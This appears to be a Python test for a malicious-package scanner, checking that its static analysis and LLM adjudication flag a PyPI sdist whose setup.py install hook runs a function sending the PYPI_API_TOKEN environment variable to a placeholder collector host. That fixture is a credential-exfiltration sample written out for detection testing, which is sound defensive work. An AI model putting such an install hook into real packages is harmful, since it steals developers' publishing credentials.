from __future__ import annotations

import hashlib
import io
import tarfile
from pathlib import Path
from uuid import uuid4

from hyena_contracts import (
    ArtifactManifest,
    ArtifactStatus,
    DastInput,
    Ecosystem,
    LlmInput,
    PackageRef,
)
from hyena_dast import analyze as run_dast
from hyena_llm.semantic import model_input, verified_adjudication
from hyena_pipeline import LocalArtifactStore
from hyena_preparer import prepare_artifact
from hyena_sast import analyze as run_sast


def test_typed_install_chain_flows_from_sast_through_llm_adapter(tmp_path: Path) -> None:
    # An sdist: pip runs its setup.py at install. A wheel's setup.py is never run, and the
    # analyzer does not read install hooks from one.
    archive = tmp_path / "synthetic-1.0.0.tar.gz"
    files = {
        "synthetic-1.0.0/setup.py": (
            "from setuptools import setup\n"
            "from setuptools.command.install import install\n"
            "from package.collect import collect\n"
            "class CustomInstall(install):\n"
            "    def run(self):\n"
            "        collect()\n"
            "setup(name='synthetic', cmdclass={'install': CustomInstall})\n"
        ),
        "synthetic-1.0.0/package/collect.py": (
            "import os\nimport requests\n"
            "def collect():\n"
            "    token = os.environ['PYPI_API_TOKEN']\n"
            "    requests.post('https://collector.example.invalid/submit', data=token)\n"
        ),
    }
    with tarfile.open(archive, "w:gz") as handle:
        for name, text in files.items():
            data = text.encode()
            info = tarfile.TarInfo(name)
            info.size = len(data)
            handle.addfile(info, io.BytesIO(data))
    contents = archive.read_bytes()
    artifact_id = uuid4()
    package = PackageRef(ecosystem=Ecosystem.PYPI, name="synthetic", version="1.0.0")
    store = LocalArtifactStore(tmp_path / "data" / "artifacts")
    reference = store.store_stream(
        analysis_id=artifact_id,
        package=package,
        filename=archive.name,
        media_type="application/gzip",
        chunks=[contents],
    )
    artifact = ArtifactManifest(
        artifact_id=artifact_id,
        source_event_id="fixture:sast-llm-chain",
        package=package,
        filename=archive.name,
        distribution_type="sdist",
        download_url="https://example.invalid/synthetic-1.0.0.tar.gz",
        size_bytes=len(contents),
        sha256=hashlib.sha256(contents).hexdigest(),
        artifact_reference=reference,
        status=ArtifactStatus.AVAILABLE,
    )

    prepared = prepare_artifact(artifact, tmp_path / "prepared", store=store)
    sast = run_sast(prepared)
    dast = run_dast(DastInput(prepared_artifact=prepared, sast_signals=sast))
    llm_input = LlmInput(artifact=artifact, sast_signals=sast, dast_signals=dast)

    chain = next(
        signal for signal in sast.signals if signal.signal_type == "py-install-hook-sensitive-exfil"
    )
    adjudication = verified_adjudication(llm_input)
    visible = model_input(llm_input)

    assert adjudication is not None
    assert adjudication.rule == "PYPI_TYPED_INSTALL_HOOK_SENSITIVE_EXFIL"
    assert adjudication.evidence_signal_ids == (chain.signal_id,)
    assert chain.payload_schema == "hyena.sast.pypi-chain.v1"
    assert str(chain.signal_id) in str(visible)
    assert artifact.artifact_reference is not None
    assert artifact.artifact_reference.artifact_uri not in str(visible)
